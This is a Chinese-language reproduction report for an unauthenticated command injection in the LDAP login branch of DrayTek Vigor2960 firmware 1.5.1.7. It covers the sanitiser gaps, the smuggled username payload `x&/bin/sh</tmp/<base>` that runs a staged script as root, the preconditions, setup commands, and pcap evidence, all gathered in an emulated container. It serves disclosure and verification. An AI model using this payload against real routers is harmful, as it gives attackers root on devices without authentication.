# VULN-ldapcheck-jsonget-cmdinj —— DrayTek Vigor2960 1.5.1.7 未认证 `authuser` LDAP 分支 `json get ldap_user.%s_%s.group` 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=authuser`（handler vaddr 0x2ee30，**无会话门、无 Cookie**）→ LDAP 分支 0x2f61c → 包装函数 0x2b104 → sink 0x2b3e4
- 触发机理：
  - `formusername` 经 0xb180 base64 解码 + 0xac80 清洗：把 `; % \` | > ' " $`、TAB/LF/CR 换成 `+`，`&&`→`++`，但**保留单个 `&`、`<`、`/`、`#`、空格**
  - 当 `general_conf.base.status=enable` 且 `general_conf.base.auth_type=ldap` 时走 LDAP 分支；`/usr/bin/ldap_check` 第一行输出含 `ok` 才继续到 sink
  - sink：`snprintf(buf, 0x80, "json get ldap_user.%s_%s.group", 用户名, 远端IP)` → `run_command`（0x16e64 → `popen(...,"r")` → `/bin/sh -c`）；用户名只把 `' '`、`'.'` 映射成 `^`，**不加引号/不转义**；IP 的 `.` 映射成 `-`
  - 用户名 `x&/bin/sh</tmp/<base>` → shell 行 `json get ldap_user.x&/bin/sh</tmp/<base>_172-17-0-1.group`：`&` 起第二条命令，`<` 把固件 `/tmp`（容器 `/fw/tmp`）里预置的脚本喂给 `/bin/sh` 以 root 执行（CGI 的 popen 子进程为 root）
- 可观察现象（**未认证**，无 Cookie）：
  - 对照（良性用户名）：`rv4ld_<tag>_u` → LDAP bind 成功、无 marker；`/fw/tmp/jsonstatus.txt` 里出现 `ldap_user.<用户名>_172-17-0-1`
  - 对照（无 `&`）：`x/bin/sh</tmp/<base>` → 不构成命令分隔，无 marker
  - 对照（停掉 LDAP responder 后同一 payload）：`/usr/bin/ldap_check` 打 `Incorrect`，sink 不被触达，无 marker
  - 触发：`x&/bin/sh</tmp/<base>` → 容器内 `/tmp/<marker>` 被创建，内容 = 本次 `REPRO_NONCE` + `uid=0(root) gid=0(root)`
  - LDAP responder 日志出现 payload 的 bind DN `cn=x&/bin/sh</tmp/<base>,dc=test`（证明请求真的走到 LDAP 检查）
- 证据（本目录）：
  - `evidence/VULN-ldapcheck-jsonget-cmdinj.pcap` —— 50 帧真实 dumpcap 抓包（sha256 `b3a2c9924cb1d43f4300fc730b1cf56146b8a88d17427913fd221482e1717c80`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-ldapcheck-jsonget-cmdinj.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**门户门户认证启用并走 LDAP**：`general_conf.base.status=enable`、`general_conf.base.auth_type=ldap`、`general_conf.base.ldap_profile=profile`；`ldap.profile.status=enable`、`serverip=127.0.0.1`、`port=389`、`cid=cn`、`bind_type=0`、`tls=disable`、`base_dn` 必须是 **uci list**（`list 'base_dn' 'dc=test'`，普通 `option` 时 `config_list_foreach` 取不到值，`ldap_check` 直接 `continue`）；这些都由 PoC 通过 `docker exec ... chroot /fw /sbin/uci` 幂等设置
- 需要**能 bind/search 成功的 LDAP 服务**：PoC 把一个最小 BER responder 内嵌在脚本里，写到容器 `/fw/tmp/rv4_ldapmock.py` 并以 `docker exec` 后台启动，**只绑容器内 127.0.0.1:389**，不联系任何外部主机
- 需要预置脚本文件名与 CGI 拼出的后缀匹配：CGI 会把 `<设备看到的客户端 IP>` 的 `.` 换成 `-` 拼在文件名后。PoC 先用良性用户名发一次 `authuser`，从 `/fw/tmp/jsonstatus.txt` 的 `ldap_user.<用户名>_<ip>` 键读出该后缀（本次为 `172-17-0-1`）；读不到时回退到容器默认网关/`127-0-0-1`
- 需要 `docker exec` 读回 marker（chroot 的 `/tmp` = 容器 `/fw/tmp`）与 LDAP responder 日志（容器 `/tmp/rv4_ldapmock.log`）
- 触发只写一个 marker 文件（nonce + `id`），未做破坏性操作；LDAP responder 在 PoC 结束时保持运行（幂等，可复用）
- 明确规定不覆盖：真机；`login` 动作的 LDAP 分支（0x2ba84，需要 `HTTPS=on`，纯 HTTP 端口触达不到）；`auth_from` 为 PPTP/L2TP/PPPoE/OpenVPN/IPsec 的分支；`/usr/bin/ldap_check` 脚本自身的 `json set ldap_user.${tmp_user}_${tmp_ip}`（shell 变量展开，不重新解析操作符）

## 3. 复现环境

- 固件：`Vigor2960 1.5.1.7`（revision 8229）UBIFS rootfs 解包到镜像 `/fw`；ARM 32-bit EABI4 LSB（glibc 2.7）
- 容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`）；`/etc/config` → `/etc/persistence/config`
- 容器自身（非 chroot）有 `python3`，PoC 用它起内嵌的 127.0.0.1:389 BER LDAP responder
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（**本次验证实例**：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`）；验证完 `docker rm -f`

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
timeout 90 bash -c 'until curl -s --noproxy "*" -o /dev/null -w "%{http_code}" \
  http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done'
cd "$PROJ"
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
  poc/vuln-ldapcheck-jsonget-cmdinj.py --target http://127.0.0.1:18096 \
  --cve VULN-ldapcheck-jsonget-cmdinj --project "$PROJ" \
  --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 单独试跑：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-ldapcheck-jsonget-cmdinj.py --target http://127.0.0.1:18096`（PoC 自己配 uci、起 LDAP responder、铺 helper，幂等）。

本次生成该 PCAP 的实例：容器 `vigor2960-rv4`、端口 `18124`、filter `tcp port 18124`（`evidence/MAP.tsv` 可查）。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-ldapcheck-jsonget-cmdinj.pcap`，50 帧，sha256 `b3a2c9924cb1d43f4300fc730b1cf56146b8a88d17427913fd221482e1717c80`
- 本次运行 nonce：`RV-d5965d00fc5ccdfca7220a31`（见 `MANIFEST.json`；PCAP 原始字节可检索），`verified_at` `2026-12-22T04:16:10Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18124`，started_at=`2026-12-22T04:09:43Z`，stopped_at=`2026-12-22T04:10:01Z`，tag=`rv-VULN-ldapcheck-jsonget-cmdinj-1797912583-2510866`
- 逐流摘要（共 4 个未认证 POST / 4 个响应；**全部请求无 `Cookie` 头**，均带 `X-Repro-Nonce`）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=authuser&formusername=<base64 "rv4ld_RVd5965d00_u">&formpassword=<base64 "somepass">&URL=http://example.com&HOST=example.com`（**良性对照**） | 8 | 200，`Duplicated Login` HTML（585 字节） |
| 18 | `formusername=<base64 "x/bin/sh</tmp/rv4h_RVd5965d00">`（**无 `&` 对照**） | 20 | 200 `{"response": {"status": -2, ...}}` |
| 30 | `formusername=<base64 "x&/bin/sh</tmp/rv4h_RVd5965d00">`（**LDAP responder 已停** 的对照） | 34 | 200，JS `alert("Wrong Username or Password!!")`（123 字节） |
| 44 | `formusername=<base64 "x&/bin/sh</tmp/rv4h_RVd5965d00">`（**触发**，responder 已重启） | 46 | 200 `{"response": {"status": -2, ...}}`（命令已执行） |

### 5.2 关键响应 / 容器观测

- 帧 44→46 后：`/fw/tmp/rv4ldap_RVd5965d00_pwn` 内容 = `RV-d5965d00fc5ccdfca7220a31\nuid=0(root) gid=0(root)\n`（row 1 是本次 nonce，row 2 是 `id` 输出）
- LDAP responder 日志（容器 `/tmp/rv4_ldapmock.log`）出现 `bind dn='cn=x&/bin/sh</tmp/rv4h_RVd5965d00,dc=test'`
- 对照（帧 6 良性用户名）后 marker 不存在；`/fw/tmp/jsonstatus.txt` 有 `ldap_user.rv4ld_RVd5965d00_u_172-17-0-1`（同时给出客户端 IP 后缀）
- 对照（帧 18 无 `&`）后 marker 不存在；对照（帧 30 responder 停止）返回 JS 错误页且 marker 不存在（`ldap_check` 打 `Incorrect`，sink 未触达）
- `jsonstatus.txt` 中同时能看到 payload 用户名对应的 key（`x&/bin/sh</tmp/rv4h_..._172-17-0-1`），说明 `ldap_check` 成功返回 `ok`
- 每次请求都带 `X-Repro-Nonce: RV-d5965d00fc5ccdfca7220a31`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 配置 | uci：portal enable + auth_type=ldap + ldap.profile + base_dn list | `uci show ldap` 有 `base_dn=dc=test` 等 | 一致 |
| 服务 | 容器内 127.0.0.1:389 LDAP responder | `/proc/net/tcp` 有 0100007F:0185 LISTEN | LISTEN |
| 对照 | 良性用户名 | ldap_check ok，无 marker | 无 marker；jsonstatus 有 `ldap_user.<u>_<ip>` |
| 对照 | 无 `&` 用户名 | 无命令分隔，无 marker | 无 marker |
| 对照 | 同 payload，responder 停止 | ldap_check Incorrect，无 marker | JS 错误页，无 marker |
| 触发 | `x&/bin/sh</tmp/<base>` | 执行 helper，marker = nonce + root | marker 内容一致 |
| 日志 | responder 日志 | 出现 payload bind DN | 出现 |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 WAN 侧暴露
- LDAP 服务是 PoC 内嵌的最小 BER responder（只答 bind/search 成功），**未联系任何外部或真实 LDAP**；真实 LDAP 环境下的可用性未验证
- 需要门户启用 + LDAP 配置（非出厂默认）；真机上攻击者可利用的前提取决于部署
- 未动态验证 `login` 动作的 LDAP 分支（需要 `HTTPS=on`）、`auth_from` 为 PPTP/L2TP/PPPoE/OpenVPN/IPsec 的分支
- `/usr/bin/ldap_check` 脚本自身 `json set ldap_user.${tmp_user}_${tmp_ip}` 的未引号写法未构成注入（shell 变量不重解析），未作为漏洞点
- 触发只写 marker（nonce + `id`），未做持久化/横向利用
- hunt 阶段证据在 `../draytek_vigor2960_1.5.1.7_hunt9/hunt/findings/VULN-ldapcheck-jsonget-cmdinj.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `authuser` 0x2ee30（0xb180 base64 解码、0xac80 清洗）、0xc518 auth_type 分支、0x2f61c LDAP 分支、0x2b104 LDAP 包装（0x2b30c `strstr("ok")`）、0x2b3e4 snprintf（模板 0x3999c `json get ldap_user.%s_%s.group`）、0x2b414 `run_command`（0x16e64 → popen 0xa8d8）、0x2b398..0x2b3e0 用户名变换；rootfs 脚本 `/usr/bin/ldap_check`
- 关联：`VULN-ldap-search-dn-cmdinj`（另一 LDAP 相关注入，已认证）
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
